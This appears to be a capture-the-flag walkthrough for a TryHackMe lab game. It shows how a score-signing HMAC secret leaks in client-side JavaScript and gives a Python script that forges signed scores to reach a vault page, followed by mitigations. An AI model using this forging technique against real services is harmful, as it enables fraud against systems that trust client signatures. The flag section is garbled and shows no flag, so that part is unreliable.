# TryHackMe Sidequest 2026 – SQ1: The Unwinnable Game

> A web security walkthrough exploring exposed HMAC secrets, client-side trust issues, JavaScript analysis, and automated score submission.

## Challenge Information

| Category    | Details                                                           |
| ----------- | ----------------------------------------------------------------- |
| Platform    | TryHackMe                                                         |
| Event       | Sidequest 2026                                                    |
| Challenge   | SQ1 – The Unwinnable Game                                         |
| Target Port | 31337                                                             |
| Difficulty  | Unverified                                                        |
| Focus       | Web Application Security                                          |
| Tools       | Kali Linux, cURL, Python 3                                        |
| Objective   | Investigate the score verification mechanism and access the vault |

## 1. Objective

Investigate the web application to understand how the game validates submitted scores and determine whether its score verification mechanism can be manipulated.

The investigation focuses on:

- Web enumeration
- JavaScript source code analysis
- HMAC-SHA256 signature generation
- HTTP API interaction
- Python automation
- Session handling

## 2. Initial Enumeration

Start the TryHackMe target machine and connect to the TryHackMe VPN.

Set the target IP:

```bash
export TARGET_IP=<TARGET_IP>
```

Check whether the application is accessible:

```bash
curl -s http://$TARGET_IP:31337/
```

## 3. JavaScript Analysis

Download the application's JavaScript file:

```bash
curl -s http://$TARGET_IP:31337/static/game.js -o game.js
```

Inspect the source:

```bash
cat game.js
```

Search for potentially sensitive information:

```bash
grep -inE 'secret|hmac|score|sig' game.js
```

### Finding: Exposed HMAC Secret

The JavaScript source contains:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The score signature is generated using:

```javascript
const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
```

**Security observation:** The HMAC secret is exposed in publicly accessible client-side JavaScript.

This potentially allows an attacker to reproduce valid score signatures independently of the game's interface.

## 4. Vulnerability Analysis

The application uses HMAC-SHA256 to generate signatures for submitted scores.

Expected signature-generation logic:

```text
HMAC-SHA256(secret, score)
```

The security issue is not the HMAC algorithm itself. The issue is the exposure of the secret key.

If the server relies on this exposed secret to authenticate score submissions, an attacker may be able to generate valid signatures for arbitrary score values.

**Potential vulnerability:** Insecure client-side secret management and improper trust in client-generated data.

## 5. Automated Score Submission

Create a Python script:

```bash
nano solve.py
```

### Python Exploitation Script

```python
import requests
import hmac
import hashlib

URL = "http://TARGET_IP:31337"
SECRET = b"yeti-loves-round-numbers"

session = requests.Session()
session.get(URL)

scores = [10, 50, 100, 500, 1000, 5000, 10000]

for score in scores:

    signature = hmac.new(
        SECRET,
        str(score).encode(),
        hashlib.sha256
    ).hexdigest()

    response = session.post(
        URL + "/api/score",
        json={
            "score": score,
            "sig": signature
        }
    )

    print(f"Score {score}: {response.text}")

    try:
        if response.ok and response.json().get("won"):
            print("[+] Game won!")

            vault = session.get(URL + "/vault")
            print(vault.text)
            break

    except ValueError:
        print("[-] Invalid JSON response")
```

Replace `TARGET_IP` with the assigned target IP.

### Execute

```bash
python3 solve.py
```

### Script Functionality

1. Establishes an HTTP session.
2. Generates HMAC-SHA256 signatures.
3. Submits score and signature pairs.
4. Checks the server response.
5. Attempts vault access if the server confirms a win.

**Note:** The tested scores are examples, not verified winning values. Inspect the game's actual server-side validation logic and API responses to establish the winning condition.

## 6. Vault Access

If the application confirms a successful game result, the script requests:

```http
GET /vault
```

The same HTTP session is reused to preserve session cookies.

Inspect the returned HTML for the challenge flag.

## 7. Flag

| Task   | Status         |
| ------ | -------------- |
| Flag 1 | Verified&#x20; |

```text
Flag 1: 8. Key Learnings
```

- Identified an exposed cryptographic secret in client-side JavaScript.
- Investigated HMAC-SHA256 signature generation.
- Explored HTTP API requests using Python.
- Practised session management with the Requests library.
- Examined the security implications of trusting client-generated values.
- Learned the importance of server-side validation.

## 9. Recommended Mitigations

| Security Issue             | Recommended Mitigation                                |
| -------------------------- | ----------------------------------------------------- |
| Exposed HMAC secret        | Store cryptographic secrets exclusively on the server |
| Client-side trust          | Validate scores and game rules server-side            |
| Arbitrary score submission | Enforce legitimate game-state transitions             |
| Automated requests         | Implement appropriate rate limiting                   |
| Session security           | Apply secure cookie and authorization controls        |

## 10. Tools & Technologies

- Kali Linux
- cURL
- Python 3
- Requests
- HMAC-SHA256
- JavaScript
- HTTP/REST API

---

**Platform:** TryHackMe
**Event:** Sidequest 2026
**Challenge:** SQ1 – The Unwinnable Game
**Focus Area:** Web Application Security

*This walkthrough documents an authorized security-testing exercise in the TryHackMe lab environment.*

## Disclaimer

All testing described here is limited to authorized TryHackMe lab environments. Do not apply these techniques to systems without explicit permission.
